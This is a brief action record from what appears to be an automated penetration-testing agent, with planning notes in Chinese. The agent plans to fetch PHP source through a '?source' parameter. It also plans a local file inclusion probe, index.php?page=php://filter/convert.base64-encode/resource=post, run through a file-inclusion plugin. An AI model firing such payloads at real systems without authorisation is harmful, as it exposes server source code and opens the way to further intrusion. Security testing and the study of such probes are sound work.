# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 尝试?source参数获取PHP源码+文件包含插件探测page参数

## Params

```json
{"@action":"tool_compose","human_readable_thought":"尝试?source参数获取PHP源码+文件包含插件探测page参数","identifier":"source_param_and_plugin","tool_compose_payload":"[{\"call_id\":\"try_source_param\",\"tool_name\":\"do_http_request\",\"call_intent\":\"尝试Apache ?source和?highlight参数直接查看post.php源码，这是老版mod_php特性\",\"depends_on\":[]},{\"call_id\":\"mitm_plugin_page\",\"tool_name\":\"文件包含\",\"call_intent\":\"用MITM插件对index.php?page=php://filter/convert.base64-encode/resource=post进行专用LFI检测，插件可能用不同编码方式\",\"depends_on\":[]}]"}
```

